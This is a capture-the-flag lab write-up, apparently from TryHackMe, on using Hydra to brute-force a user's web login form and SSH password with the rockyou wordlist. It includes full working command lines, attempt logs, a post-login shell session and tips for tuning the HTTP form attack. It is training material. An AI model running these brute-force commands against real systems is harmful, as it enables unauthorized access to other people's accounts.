# Hydra 

Brute forcing HTML form (POST), SSH passwords for the challenge questions in this one. Multiple formats supported &  listed in the original dev's <a href="https://github.com/vanhauser-thc/thc-hydra">repo</a>.

### Questions

#### Q: Use Hydra to brute-force molly's web password. What is the value of flag 1?
A: THM{26******************************}

```bash
##doesn't work with only 'incorrect' and '/' need to be '/login': 
##----------------------------------------------------------------
#hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.66.145.123 http-post-form "/:username=^USER^&password=^PASS^:F=Your username or password is incorrect." -V 

hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.66.145.123 http-post-form "/login:username=^USER^&password=^PASS^:F=Your username or password is incorrect." -V 
#...
ATTEMPT] target 10.66.145.123 - login "molly" - pass "butterfly" - 32 of 14344398 [child 4] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "purple" - 33 of 14344398 [child 2] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "angel" - 34 of 14344398 [child 5] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "jordan" - 35 of 14344398 [child 10] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "liverpool" - 36 of 14344398 [child 1] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "justin" - 37 of 14344398 [child 6] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "loveme" - 38 of 14344398 [child 0] (0/0)
#...
[80][http-post-form] host: 10.66.145.123   login: molly   password: s**********
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-08 22:04:17
```
<br />



#### Q: Use Hydra to brute-force molly's SSH password. What is the value of flag 2?
A: THM{c8******************************}

```bash
hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.66.145.123 -t 4 ssh
#...
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "sunshine" - 26 of 14344398 [child 3] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "chocolate" - 27 of 14344398 [child 2] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "password1" - 28 of 14344398 [child 0] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "soccer" - 29 of 14344398 [child 1] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "anthony" - 30 of 14344398 [child 3] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "friends" - 31 of 14344398 [child 2] (0/0)
[ATTEMPT] target 10.66.145.123 - login "molly" - pass "butterfly" - 32 of 14344398 [child 0] (0/0)
#...
[22][ssh] host: 10.66.145.123   login: molly   password: b*****
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-08 22:14:21

root@ip-10-66-101-29:~# ssh molly@10.66.145.123
molly@ip-10-66-145-123:~$ id
uid=1001(molly) gid=1001(molly) groups=1001(molly)
molly@ip-10-66-145-123:~$ whoami
molly
molly@ip-10-66-145-123:~$ sudo -l
[sudo] password for molly: 
Sorry, user molly may not run sudo on ip-10-66-145-123.
molly@ip-10-66-145-123:~$ ls -la
total 36
drwxr-xr-x 3 molly molly 4096 Dec 17  2019 .
drwxr-xr-x 4 root  root  4096 Dec 17  2019 ..
-rw------- 1 molly molly   42 Dec 17  2019 .bash_history
-rw-r--r-- 1 molly molly  220 Dec 17  2019 .bash_logout
-rw-r--r-- 1 molly molly 3771 Dec 17  2019 .bashrc
drwx------ 2 molly molly 4096 Dec 17  2019 .cache
-rw-rw-r-- 1 molly molly   38 Dec 17  2019 flag2.txt
-rw-r--r-- 1 molly molly  655 Dec 17  2019 .profile
-rw------- 1 molly molly  604 Dec 17  2019 .viminfo
molly@ip-10-66-145-123:~$ cat flag2.txt 
THM{c8******************************}

```

### Conclusion 

For HTTP Form attempts, pay careful attention to the "F" failure phrase to make sure it matches the phrase that comes back in the HTTP response for a wrong login attempt, e.g. ' http-post-form "/:username=^USER^&password=^PASS^:F=Your username or password is incorrect." '

Also, for HTTP Form attempts, double check that the path is the actual landing page - "/" -->  "/login" - not the start page of the re-direct.   



